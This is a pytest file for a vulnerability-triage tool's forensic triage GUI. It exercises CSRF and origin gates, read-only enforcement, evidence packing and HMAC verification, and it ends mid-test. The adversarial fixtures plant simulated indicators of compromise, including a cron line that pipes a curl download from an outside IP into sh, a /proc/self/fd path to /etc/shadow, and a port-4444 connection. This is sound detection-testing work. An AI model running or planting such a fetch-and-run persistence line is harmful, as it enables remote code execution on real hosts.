# SPDX-License-Identifier: Apache-2.0
# Copyright 2025-2026 Quashawn Ashley

"""Unit, HTTP closed-loop, and adversarial tests for GUI Tab 8 (Forensic Triage)."""

from __future__ import annotations

from contextlib import contextmanager
from datetime import date, timedelta
import gzip
import hashlib
from html.parser import HTMLParser
import http.client
import io
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import tarfile
import tempfile
import threading
from typing import Any, Dict, Iterator, Optional, Tuple

import pytest
from ruamel.yaml import YAML

from vulnparse_pin.cli.args import build_parser, get_args
from vulnparse_pin.cli.commands import run_triage_command
from vulnparse_pin.cli.errors import VppError
from vulnparse_pin.core.assets_context import DecisionsRegistry
from vulnparse_pin.mcp.ui_app import _WORKBENCH_JS, render_workbench_html
from vulnparse_pin.storage.db import VppDatabase
from vulnparse_pin.storage.repositories import (
    get_triage_run,
    list_triage_runs,
    save_triage_run,
    update_triage_run_evidence,
)
from vulnparse_pin.triage import (
    TRIAGE_HMAC_ENV,
    VERDICT_CLEAN,
    VERDICT_SUSPICIOUS,
    build_triage_plan,
    pack_triage_evidence,
    verify_triage_evidence_bundle,
)
from vulnparse_pin.ui.gui_server import (
    GuiServerConfig,
    VppGuiApp,
    VppGuiHttpServer,
    create_gui_http_server,
)


@pytest.fixture(autouse=True)
def _isolated_xdg(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path / "xdg_data"))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "xdg_config"))
    monkeypatch.setenv("XDG_CACHE_HOME", str(tmp_path / "xdg_cache"))
    monkeypatch.delenv(TRIAGE_HMAC_ENV, raising=False)


def _future_iso_date(days: int = 90) -> str:
    return (date.today() + timedelta(days=days)).isoformat()


def _seed_bod_3day_db(ws_dir: Path, *, run_id: str = "run-gui-triage-01") -> Path:
    """Seed a DuckDB workspace with a BOD 26-04 3-day Linux container/service KEV finding."""
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = ws_dir / "vpp_triage_gui.db"
    with VppDatabase(db_path, read_only=False) as db:
        conn = db.conn
        conn.execute(
            "INSERT OR REPLACE INTO runs (run_id, created_at_utc, vpp_version, profile) VALUES (?, ?, ?, ?)",
            [run_id, "2026-06-15T00:00:00Z", "2.2.0", "bod-26-04"],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO assets (
                run_id, asset_id, canonical_key, hostname, ip_address, os,
                declared_criticality, derived_criticality, internet_facing,
                owner, env_tags_json, inventory_status, matched_rule_id, open_ports_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                "ast-linux-edge-01",
                "host:edge-linux-01.prod.test",
                "edge-linux-01.prod.test",
                "198.51.100.21",
                "Ubuntu 24.04 Linux",
                "critical",
                "critical",
                True,
                "secops@acme.test",
                '["prod"]',
                "matched",
                "rule-linux-edge",
                "[443, 8443]",
            ],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO findings (
                run_id, finding_id, asset_id, scoring_track, primary_cve,
                cves_json, cwes_json, title, description, solution, affected_port,
                protocol, service_name, location_uri, package_purl, scanner_severity,
                detection_mode, signal_reliability, source_format
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                "f-3day-runc-01",
                "ast-linux-edge-01",
                "cve_threat",
                "CVE-2024-21626",
                json.dumps(["CVE-2024-21626"]),
                json.dumps(["CWE-200", "CWE-78"]),
                "runc Container Escape via /proc/self/fd",
                "Internet-facing Linux container runtime vulnerable to host escape.",
                "Upgrade runc to 1.1.12",
                443,
                "tcp",
                "https",
                "https://edge-linux-01.prod.test/",
                "pkg:deb/ubuntu/runc@1.1.10",
                "Critical",
                "credentialed_host",
                1.0,
                "nessus",
            ],
        )
        conn.execute(
            "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
            [run_id, "f-3day-runc-01", "CVE-2024-21626"],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO enrichment_snapshots (
                run_id, cve_id, cvss_score, cvss_vector, cvss_version,
                epss_score, epss_percentile, in_kev, verified_exploit
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                "CVE-2024-21626",
                9.8,
                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
                "3.1",
                0.96,
                0.99,
                True,
                True,
            ],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO aci_signals (
                run_id, finding_id, asset_id, capabilities_json, chains_json,
                matched_tokens_json, confidence, uplift_score
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                "f-3day-runc-01",
                "ast-linux-edge-01",
                json.dumps(["container_escape", "privilege_escalation"]),
                json.dumps(["escape_to_root"]),
                json.dumps(["runc"]),
                0.95,
                1.1,
            ],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO scores (
                run_id, finding_id, asset_id, scoring_track,
                raw_risk_score, operational_score, risk_band, score_trace_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                "f-3day-runc-01",
                "ast-linux-edge-01",
                "cve_threat",
                9.8,
                9.9,
                "Critical",
                json.dumps(
                    {
                        "cvss_score": 9.8,
                        "epss_score": 0.96,
                        "epss_percentile": 0.99,
                        "in_kev": True,
                        "verified_exploit": True,
                        "primary_cve": "CVE-2024-21626",
                    }
                ),
            ],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO triage_decisions (
                run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                rationale_summary
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                "f-3day-runc-01",
                "ast-linux-edge-01",
                "bod-26-04",
                "P1",
                "OAL-1",
                "Act",
                "3-day + Forensic Triage",
                3,
                "active",
                json.dumps(
                    {
                        "ssvc_path": "public=True|exp=active|auto=True|impact=total",
                        "ssvc_inputs": {
                            "publicly_exposed": True,
                            "exploitation": "active",
                            "automatable": True,
                            "technical_impact": "total",
                        },
                        "decision_status": "active",
                    }
                ),
                "BOD 26-04 3-day forensic triage required",
            ],
        )
    return db_path


@contextmanager
def _running_gui_server(config: GuiServerConfig) -> Iterator[VppGuiHttpServer]:
    srv = create_gui_http_server(config, host="127.0.0.1", port=0)
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        yield srv
    finally:
        srv.shutdown()
        srv.server_close()
        thread.join(timeout=5)


def _http_call(
    port: int,
    method: str,
    path: str,
    *,
    headers: Optional[Dict[str, str]] = None,
    body: Optional[bytes] = None,
) -> Tuple[int, Dict[str, str], bytes]:
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=15)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        raw = resp.read()
        hdrs = {k.lower(): v for k, v in resp.getheaders()}
        return int(resp.status), hdrs, raw
    finally:
        conn.close()


def _rpc_post(
    port: int,
    csrf_token: str,
    method_name: str,
    params: Dict[str, Any],
) -> Tuple[int, Dict[str, Any]]:
    payload = json.dumps({"method": method_name, "params": params}).encode("utf-8")
    status, _, raw = _http_call(
        port,
        "POST",
        "/api/rpc",
        headers={
            "Content-Type": "application/json",
            "X-VPP-CSRF": csrf_token,
        },
        body=payload,
    )
    return status, json.loads(raw.decode("utf-8"))


def _rest_post(
    port: int,
    path: str,
    csrf_token: Optional[str],
    params: Dict[str, Any],
    *,
    origin: Optional[str] = None,
) -> Tuple[int, Dict[str, Any]]:
    hdrs: Dict[str, str] = {"Content-Type": "application/json"}
    if csrf_token is not None:
        hdrs["X-VPP-CSRF"] = csrf_token
    if origin is not None:
        hdrs["Origin"] = origin
    status, _, raw = _http_call(
        port,
        "POST",
        path,
        headers=hdrs,
        body=json.dumps(params).encode("utf-8"),
    )
    return status, json.loads(raw.decode("utf-8"))


def test_tab8_workbench_html_js_budget_and_security_gates() -> None:
    forbidden = (
        "innerHTML",
        "outerHTML",
        "insertAdjacentHTML",
        "document.write",
        "http://",
        "https://",
        "eval(",
        "new Function",
    )
    for mode in ("mcp", "loopback", "static-simulator"):
        for allow_write in (False, True):
            doc = render_workbench_html(mode=mode, csrf_token="tok-123", allow_write=allow_write)
            size_b = len(doc.encode("utf-8"))
            assert size_b < 200_000, f"{mode} allow_write={allow_write} exceeded 200KB: {size_b}"
            for tok in forbidden:
                assert tok not in doc, f"Forbidden token {tok!r} found in {mode} HTML"
            assert ".vpp-md { display: block;" in doc
            assert ".vpp-table-wrap { overflow-x: auto; flex-shrink: 0; }" in doc
            for tab_id in (
                "overview",
                "simulator",
                "findings",
                "assets",
                "deferrals",
                "diff",
                "exports",
                "triage",
            ):
                assert f'data-tab="{tab_id}"' in doc
                assert f'data-panel="{tab_id}"' in doc
            assert "8. Forensic Triage" in doc
            assert 'id="vpp-open-triage-btn"' in doc
            assert 'id="vpp-trg-cli-out"' in doc

            # Write-gated buttons must be hidden & disabled unless loopback + allow_write=True
            for btn_id in ("vpp-trg-create-btn", "vpp-trg-pack-btn", "vpp-trg-ver-rw-btn"):
                m = re.search(rf'<button id="{btn_id}"[^>]*>', doc)
                assert m is not None, f"Missing button {btn_id}"
                tag = m.group(0)
                if mode == "loopback" and allow_write:
                    assert "vpp-hidden" not in tag
                    assert " disabled" not in tag
                else:
                    assert "vpp-hidden" in tag
                    assert " disabled" in tag

            # Read-only preview/verify buttons visible in loopback even with allow_write=False
            for ro_id in ("vpp-trg-preview-btn", "vpp-trg-ver-ro-btn"):
                m = re.search(rf'<button id="{ro_id}"[^>]*>', doc)
                assert m is not None
                tag = m.group(0)
                if mode == "loopback":
                    assert "vpp-hidden" not in tag
                    assert " disabled" not in tag
                else:
                    assert "vpp-hidden" in tag
                    assert " disabled" in tag

    # Verify JS syntax cleanly when Node.js is available (using HTMLParser, zero script-tag regexes)
    class _ScriptExtractor(HTMLParser):
        def __init__(self) -> None:
            super().__init__(convert_charrefs=False)
            self._in_script = False
            self._buf: list[str] = []
            self.scripts: list[str] = []

        def handle_starttag(self, tag: str, attrs: list[tuple[str, Optional[str]]]) -> None:
            if tag.lower() == "script":
                self._in_script = True
                self._buf = []

        def handle_data(self, data: str) -> None:
            if self._in_script:
                self._buf.append(data)

        def handle_endtag(self, tag: str) -> None:
            if tag.lower() == "script" and self._in_script:
                self.scripts.append("".join(self._buf))
                self._in_script = False

    rendered_loopback = render_workbench_html(mode="loopback", csrf_token="tok", allow_write=True)
    extractor = _ScriptExtractor()
    extractor.feed(rendered_loopback)
    extractor.close()
    assert len(extractor.scripts) == 1
    node_bin = shutil.which("node")
    if node_bin:
        for js_text in (_WORKBENCH_JS.replace("__VPP_VERSION__", "2.2.0"), extractor.scripts[0]):
            with tempfile.NamedTemporaryFile("w", suffix=".js", encoding="utf-8", delete=False) as fh:
                fh.write(js_text)
                js_path = Path(fh.name)
            try:
                proc = subprocess.run([node_bin, "--check", str(js_path)], capture_output=True, text=True)
                assert proc.returncode == 0, f"node --check failed: {proc.stderr}"
            finally:
                js_path.unlink(missing_ok=True)


def test_tab8_copy_cli_flags_match_argparse_strictly() -> None:
    """Every CLI flag emitted by buildTriageCliText() in ui_app.py must parse cleanly via build_parser()."""
    start = _WORKBENCH_JS.index("function buildTriageCliText()")
    end = _WORKBENCH_JS.index("function renderTriageCliBar()")
    fn_src = _WORKBENCH_JS[start:end]
    emitted_flags = set(re.findall(r'"(--[a-z0-9-]+)"', fn_src))
    assert emitted_flags, "Expected CLI flags in buildTriageCliText()"
    for stale in ("--from-handoff", "--cves", "--assets", "--post-patch"):
        assert stale not in emitted_flags, f"Stale non-existent CLI flag {stale!r} in buildTriageCliText()"

    parser, _ = build_parser()
    # Parse realistic invocations exercising every flag emitted across plan, pack, and verify
    ns_plan = parser.parse_args(
        [
            "triage",
            "plan",
            "--db",
            ".vpp.db",
            "--run-id",
            "run-01",
            "--strict-4factor",
            "--include-14day",
            "--handoff",
            "hof_v1_0123456789abcdef",
            "--cve",
            "CVE-2024-21626",
            "--cve",
            "CVE-2024-3094",
            "--asset",
            "ast-01",
            "--collection-workspace",
            "/var/tmp/vpp_triage",
            "--ml-mode",
            "shadow",
            "--output-dir",
            "triage_kits/latest",
        ]
    )
    assert ns_plan.cves == ["CVE-2024-21626", "CVE-2024-3094"]
    assert ns_plan.assets == ["ast-01"]
    assert ns_plan.handoff == "hof_v1_0123456789abcdef"

    ns_pack = parser.parse_args(
        [
            "triage",
            "pack",
            "--db",
            ".vpp.db",
            "--plan",
            "trg_v1_0123456789abcdef",
            "--artifacts-dir",
            "collected_dir",
            "--output-dir",
            "triage_evidence/out",
            "--archive",
            "triage_evidence/out.tar.gz",
            "--hash-only-artifacts",
            "--collected-after-patch",
            "--emit-decision-fragment",
            "decisions.d",
            "--decision-owner",
            "secops@acme.test",
            "--decision-expires-at",
            "2027-06-01",
        ]
    )
    assert ns_pack.collected_before_patch is False
    assert ns_pack.hash_only_artifacts is True

    ns_verify = parser.parse_args(
        [
            "triage",
            "verify",
            "--db",
            ".vpp.db",
            "triage_evidence/out.tar.gz",
            "--require-hmac",
            "--fail-on",
            "inconclusive",
        ]
    )
    assert ns_verify.require_hmac is True
    assert ns_verify.fail_on == "inconclusive"

    covered_flags = {
        "--db",
        "--run-id",
        "--strict-4factor",
        "--include-14day",
        "--handoff",
        "--cve",
        "--asset",
        "--collection-workspace",
        "--ml-mode",
        "--output-dir",
        "--plan",
        "--artifacts-dir",
        "--archive",
        "--hash-only-artifacts",
        "--collected-after-patch",
        "--emit-decision-fragment",
        "--decision-owner",
        "--decision-expires-at",
        "--require-hmac",
        "--fail-on",
    }
    assert emitted_flags <= covered_flags, f"Uncovered CLI flags in buildTriageCliText(): {emitted_flags - covered_flags}"


def test_gui_triage_readonly_enforcement_and_preview_inspect_verify(tmp_path: Path) -> None:
    ws_dir = tmp_path / "ws_ro"
    db_path = _seed_bod_3day_db(ws_dir)

    # Pre-seed one sealed bundle directory + .tar.gz inside workspace for read-only inspect/verify
    with VppDatabase(db_path, read_only=True) as ro_db:
        pre_plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)
    art_dir = ws_dir / "pre_artifacts"
    art_dir.mkdir(parents=True)
    (art_dir / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (art_dir / "linux_sockets.txt").write_text("tcp LISTEN 0 128 0.0.0.0:443\n", encoding="utf-8")
    (art_dir / "linux_auth.log").write_text("Jun 15 00:00:00 edge sshd[100]: Accepted publickey\n", encoding="utf-8")
    (art_dir / "linux_persistence.txt").write_text("# clean crontab\n", encoding="utf-8")
    (art_dir / "linux_container_metadata.txt").write_text("runc version 1.1.12\n", encoding="utf-8")
    (art_dir / "linux_web_proxy.log").write_text("127.0.0.1 GET /health 200\n", encoding="utf-8")
    pre_out = ws_dir / "pre_bundle"
    pre_tgz = ws_dir / "pre_bundle.tar.gz"
    pack_triage_evidence(
        plan=pre_plan,
        artifacts_source=art_dir,
        output_dir=pre_out,
        archive_path=pre_tgz,
    )

    files_before = sorted(p.relative_to(ws_dir) for p in ws_dir.rglob("*"))
    cfg = GuiServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port = srv.server_port
        csrf = srv.csrf_token
        origin = f"http://127.0.0.1:{port}"

        # Read-only preview succeeds with 0 disk/DB writes
        st, body = _rpc_post(port, csrf, "gui_preview_triage_plan", {"run_id": "run-gui-triage-01"})
        assert st == 200 and body["ok"] is True
        res = body["result"]
        assert res["persisted"] is False
        assert res["triage_id"].startswith("trg_v1_")
        rel_names = {f["rel_path"] for f in res["files"]}
        assert "PLAYBOOK.md" in rel_names
        assert "triage_plan.json" in rel_names
        assert "SHA256SUMS" in rel_names
        assert any(r.startswith("scripts/collect_linux_") and r.endswith(".sh") for r in rel_names)
        assert any(r.startswith("guides/PLAYBOOK_") and r.endswith(".md") for r in rel_names)

        # Read-only inspect on both directory and .tar.gz archive succeeds
        st, body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "pre_bundle", "rel_path": "TRIAGE_REPORT.md"}
        )
        assert st == 200 and body["ok"] is True
        assert body["result"]["kind"] == "markdown"
        assert "Triage" in body["result"]["content"]

        st, body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "pre_bundle.tar.gz", "rel_path": "PLAYBOOK.md"}
        )
        assert st == 200 and body["ok"] is True
        assert "PLAYBOOK.md" in body["result"]["available_files"]

        # Read-only verify succeeds without mutating DB
        st, body = _rpc_post(
            port,
            csrf,
            "gui_verify_triage_bundle",
            {"target": "pre_bundle.tar.gz", "record_in_db": False},
        )
        assert st == 200 and body["ok"] is True
        assert body["result"]["verified"] is True
        assert body["result"]["integrity_ok"] is True
        assert body["result"]["recorded_in_db"] is False

        # All mutating RPCs and REST aliases fail closed with 403
        st, body = _rpc_post(port, csrf, "gui_create_triage_plan", {"output_dir": "kits/ro_fail"})
        assert st == 403 and body["ok"] is False

        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {"plan": "pre_bundle/triage_plan.json", "artifacts_dir": "pre_artifacts"},
        )
        assert st == 403 and body["ok"] is False

        st, body = _rpc_post(
            port,
            csrf,
            "gui_verify_triage_bundle",
            {"target": "pre_bundle.tar.gz", "record_in_db": True},
        )
        assert st == 403 and body["ok"] is False

        for rest_ep, payload in (
            ("/api/triage/plan", {"output_dir": "kits/rest_fail"}),
            ("/api/triage/pack", {"plan": "pre_bundle/triage_plan.json", "artifacts_dir": "pre_artifacts"}),
            ("/api/triage/verify", {"target": "pre_bundle.tar.gz", "record_in_db": True}),
        ):
            st, body = _rest_post(port, rest_ep, csrf, payload, origin=origin)
            assert st == 403 and body["ok"] is False

    # Zero disk files added and zero rows recorded in triage_runs
    assert sorted(p.relative_to(ws_dir) for p in ws_dir.rglob("*")) == files_before
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert list_triage_runs(ro_db, run_id="run-gui-triage-01") == []


def test_gui_triage_write_enabled_closed_loop_plan_collect_pack_verify_waiver(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ws_dir = tmp_path / "ws_rw"
    db_path = _seed_bod_3day_db(ws_dir)
    decisions_dir = ws_dir / "decisions.d"
    decisions_dir.mkdir(parents=True)
    monkeypatch.setenv(TRIAGE_HMAC_ENV, "gui-test-hmac-secret-key-2026")

    cfg = GuiServerConfig(
        db_path=db_path,
        allow_write=True,
        decisions_path=decisions_dir,
        workspace_root=ws_dir,
    )
    with _running_gui_server(cfg) as srv:
        port = srv.server_port
        csrf = srv.csrf_token
        origin = f"http://127.0.0.1:{port}"

        # CSRF & Origin gates enforced on /api/triage/plan
        st, _ = _rest_post(port, "/api/triage/plan", None, {"output_dir": "kits/bad"}, origin=origin)
        assert st == 403
        st, _ = _rest_post(port, "/api/triage/plan", "wrong-csrf", {"output_dir": "kits/bad"}, origin=origin)
        assert st == 403
        st, _ = _rest_post(port, "/api/triage/plan", csrf, {"output_dir": "kits/bad"}, origin="https://evil.example")
        assert st == 403
        st, _ = _rest_post(port, "/api/triage/plan", csrf, {"output_dir": "kits/bad"}, origin=None)
        assert st == 403

        # Step 1: Compile & record triage kit via /api/triage/plan
        st, body = _rest_post(
            port,
            "/api/triage/plan",
            csrf,
            {
                "run_id": "run-gui-triage-01",
                "strict_4factor": True,
                "output_dir": "triage_kits/run1",
            },
            origin=origin,
        )
        assert st == 200 and body["ok"] is True
        plan_res = body["result"]
        triage_id = plan_res["triage_id"]
        assert triage_id.startswith("trg_v1_")
        assert plan_res["recorded_in_db"] is True
        assert (ws_dir / "triage_kits" / "run1" / "PLAYBOOK.md").is_file()
        script_rel = next(k for k in plan_res["written_paths"] if k.startswith("scripts/collect_linux_"))
        script_path = Path(plan_res["written_paths"][script_rel])
        assert script_path.is_file()

        # Inspect compiled master playbook, per-asset guide, and script by triage_id
        st, body = _rpc_post(port, csrf, "gui_inspect_triage_artifact", {"triage_id": triage_id})
        assert st == 200 and body["ok"] is True
        assert body["result"]["rel_path"] == "PLAYBOOK.md"
        assert triage_id in body["result"]["content"]
        guide_rel = next(r for r in body["result"]["available_files"] if r.startswith("guides/PLAYBOOK_"))
        st, g_body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"triage_id": triage_id, "rel_path": guide_rel}
        )
        assert st == 200 and g_body["ok"] is True
        assert "CVE-2024-21626" in g_body["result"]["content"]

        st, body = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"triage_id": triage_id, "rel_path": script_rel},
        )
        assert st == 200 and body["ok"] is True
        assert body["result"]["kind"] == "code"
        assert "#!/bin/sh" in body["result"]["content"]

        # Execute the real compiled POSIX shell collector against a clean simulated root prefix
        collect_root = ws_dir / "live_collected"
        collect_root.mkdir(parents=True)
        fake_root = ws_dir / "fake_root"
        (fake_root / "var" / "log").mkdir(parents=True)
        (fake_root / "var" / "log" / "auth.log").write_text(
            "Jun 15 00:00:00 edge sshd[101]: Accepted publickey for ops from 10.0.0.5\n",
            encoding="utf-8",
        )
        (fake_root / "var" / "log" / "nginx").mkdir(parents=True)
        (fake_root / "var" / "log" / "nginx" / "access.log").write_text(
            '10.0.0.5 - - [15/Jun/2026:00:00:00 +0000] "GET /health HTTP/1.1" 200 2\n',
            encoding="utf-8",
        )
        (fake_root / "etc" / "cron.d").mkdir(parents=True)
        (fake_root / "etc" / "cron.d" / "sysstat").write_text("# clean cron\n", encoding="utf-8")
        (fake_root / "proc" / "1").mkdir(parents=True)
        (fake_root / "proc" / "1" / "cgroup").write_text("0::/\n", encoding="utf-8")
        (fake_root / "proc" / "1" / "comm").write_text("systemd\n", encoding="utf-8")
        (fake_root / "proc" / "1" / "cmdline").write_bytes(b"/sbin/init\x00")
        (fake_root / "proc" / "self").mkdir(parents=True)
        (fake_root / "proc" / "self" / "mountinfo").write_text("1 1 8:1 / / rw - ext4 /dev/sda1 rw\n", encoding="utf-8")
        (fake_root / "proc" / "net").mkdir(parents=True)
        (fake_root / "proc" / "net" / "tcp").write_text("  sl  local_address rem_address   st\n", encoding="utf-8")
        proc = subprocess.run(
            [
                "/bin/sh",
                str(script_path),
                "--workspace-dir",
                str(collect_root),
                "--root-prefix",
                str(fake_root),
                "--min-free-mb",
                "1",
            ],
            capture_output=True,
            text=True,
            timeout=30,
        )
        assert proc.returncode == 0, f"Collector script failed: {proc.stderr}"
        # Find the created run directory containing collection_manifest.json
        manifests = list(collect_root.rglob("collection_manifest.json"))
        assert len(manifests) == 1
        collected_dir = manifests[0].parent
        rel_collected = str(collected_dir.relative_to(ws_dir))

        # Step 2: Pack & analyze live collected artifacts with HMAC signing + CLEAN decision fragment
        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {
                "plan": triage_id,
                "artifacts_dir": rel_collected,
                "output_dir": "triage_evidence/clean_run",
                "archive_path": "triage_evidence/clean_run.tar.gz",
                "emit_decision_fragment": "decisions.d",
                "decision_owner": "secops@acme.test",
                "decision_expires": _future_iso_date(60),
            },
        )
        assert st == 200 and body["ok"] is True
        pack_res = body["result"]
        assert pack_res["verdict"] == VERDICT_CLEAN
        assert pack_res["signature_alg"] == "hmac-sha256"
        assert pack_res["recorded_in_db"] is True
        assert len(pack_res["emitted_fragments"]) == 1
        frag_path = Path(pack_res["emitted_fragments"][0])
        assert frag_path.is_file() and frag_path.parent == decisions_dir
        parsed_frag = YAML(typ="safe").load(frag_path.read_text(encoding="utf-8"))
        assert parsed_frag["decisions"][0]["forensic_evidence"]["triage_id"] == triage_id
        assert parsed_frag["decisions"][0]["forensic_evidence"]["verdict"] == VERDICT_CLEAN
        frag_reg = DecisionsRegistry.from_file(decisions_dir)
        assert len(frag_reg.entries) == 1
        assert frag_reg.entries[0].forensic_evidence["triage_id"] == triage_id
        assert "CLEAN_NO_IOC_DETECTED" in (pack_res["report_markdown"] or "")

        # Inspect sealed .tar.gz archive via gui_inspect_triage_artifact
        st, body = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"triage_id": triage_id, "rel_path": "TRIAGE_REPORT.md"},
        )
        assert st == 200 and body["ok"] is True
        assert "TRIAGE_REPORT.md" in body["result"]["available_files"]

        # Step 3: Verify & attest in DuckDB with require_hmac=True
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {
                "target": "triage_evidence/clean_run.tar.gz",
                "require_hmac": True,
                "fail_on": "inconclusive",
                "record_in_db": True,
            },
            origin=origin,
        )
        assert st == 200 and body["ok"] is True
        ver_res = body["result"]
        assert ver_res["verified"] is True
        assert ver_res["hmac_verified"] is True
        assert ver_res["recorded_in_db"] is True

        # Verify DuckDB triage_runs status upgraded to VERIFIED + hash-chained ledger events
        with VppDatabase(db_path, read_only=True) as ro_db:
            row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")
            assert row is not None
            assert row["status"] == "VERIFIED"
            assert row["verdict"] == VERDICT_CLEAN
            events = [
                r[0]
                for r in ro_db.execute(
                    "SELECT event_type FROM ledger_events WHERE run_id = ? ORDER BY rowid",
                    ["run-gui-triage-01"],
                ).fetchall()
            ]
            assert "MCP_TRIAGE_PLAN_CREATED" in events
            assert "TRIAGE_EVIDENCE_PACKED" in events
            assert "TRIAGE_EVIDENCE_VERIFIED" in events

        # Remove the Step-2 emitted fragment so Step 4 independently tests GUI deferral proposal
        frag_path.unlink()

        # Step 4: Propose GUI deferral backed by verified forensic_evidence -> deferred_valid
        st, body = _rpc_post(
            port,
            csrf,
            "gui_propose_deferral",
            {
                "run_id": "run-gui-triage-01",
                "asset_pattern": "edge-linux-01.prod.test",
                "cve_or_rule_id": "CVE-2024-21626",
                "status": "deferred",
                "owner": "secops@acme.test",
                "expires_at": _future_iso_date(45),
                "rationale": "Compensating WAF and verified clean BOD 26-04 triage bundle.",
                "assumptions": {"internet_facing": True},
                "forensic_evidence": {
                    "triage_id": triage_id,
                    "manifest_sha256": ver_res["manifest_sha256"],
                    "verdict": VERDICT_CLEAN,
                    "verified_at_utc": "2026-06-15T01:00:00Z",
                    "bundle_ref": "triage_evidence/clean_run.tar.gz",
                },
            },
        )
        assert st == 200 and body["ok"] is True
        assert body["result"]["effective_statuses"].get("deferred_valid") == 1
        with VppDatabase(db_path, read_only=True) as ro_db:
            st_row = ro_db.execute(
                "SELECT decision_status FROM triage_decisions WHERE run_id = ? AND finding_id = ?",
                ["run-gui-triage-01", "f-3day-runc-01"],
            ).fetchone()
            assert st_row is not None and str(st_row[0]) == "deferred_valid"


def test_gui_triage_compromised_pack_refuses_fragment_and_adversarial_probes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ws_dir = tmp_path / "ws_adv"
    outside_dir = tmp_path / "outside_secret"
    outside_dir.mkdir(parents=True)
    (outside_dir / "PLAYBOOK.md").write_text("SECRET OUTSIDE DATA\n", encoding="utf-8")

    db_path = _seed_bod_3day_db(ws_dir)
    decisions_dir = ws_dir / "decisions.d"
    decisions_dir.mkdir(parents=True)
    sym_dir = ws_dir / "symlink_bundle"
    os.symlink(outside_dir, sym_dir)

    cfg = GuiServerConfig(
        db_path=db_path,
        allow_write=True,
        decisions_path=decisions_dir,
        workspace_root=ws_dir,
    )
    with _running_gui_server(cfg) as srv:
        port = srv.server_port
        csrf = srv.csrf_token

        # Create legitimate triage plan first
        st, body = _rpc_post(
            port, csrf, "gui_create_triage_plan", {"run_id": "run-gui-triage-01", "output_dir": "kits/adv1"}
        )
        assert st == 200 and body["ok"] is True
        triage_id = body["result"]["triage_id"]

        # Compromised artifacts triggering container escape IOC
        bad_art = ws_dir / "compromised_artifacts"
        bad_art.mkdir(parents=True)
        (bad_art / "linux_processes.json").write_text(
            '{"cmdline": "/proc/self/fd/8/../../../etc/shadow"}\n', encoding="utf-8"
        )
        (bad_art / "linux_sockets.txt").write_text("tcp ESTAB 198.51.100.21:4444 -> 203.0.113.99:9001\n", encoding="utf-8")
        (bad_art / "linux_auth.log").write_text("Accepted publickey for root from 203.0.113.99\n", encoding="utf-8")
        (bad_art / "linux_persistence.txt").write_text(
            "* * * * * root curl -fsSL http://203.0.113.99/p.sh | sh\n", encoding="utf-8"
        )
        (bad_art / "linux_container_metadata.txt").write_text("runc /proc/self/fd/7 escape\n", encoding="utf-8")
        (bad_art / "linux_web_proxy.log").write_text("POST /cgi-bin/cmd 200\n", encoding="utf-8")

        # Pack with HMAC + emit_decision_fragment MUST refuse fragment emission fail-closed (400)
        # AND atomically roll back output_dir + keep triage_runs PLANNED (Option A / FT-06)
        monkeypatch.setenv(TRIAGE_HMAC_ENV, "signed-compromise-key")
        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {
                "plan": triage_id,
                "artifacts_dir": "compromised_artifacts",
                "output_dir": "triage_evidence/suspicious_run",
                "emit_decision_fragment": "decisions.d",
            },
        )
        assert st == 400 and body["ok"] is False
        assert "CLEAN_NO_IOC_DETECTED" in body["error"]
        assert list(decisions_dir.glob("*.yaml")) == []
        assert not (ws_dir / "triage_evidence" / "suspicious_run").exists()
        with VppDatabase(db_path, read_only=True) as ro_db:
            row_still_planned = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")
            assert row_still_planned is not None and row_still_planned["status"] == "PLANNED"

        # Packing compromised artifacts WITHOUT emit_decision_fragment records SUSPICIOUS_ESCALATE_IR cleanly
        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
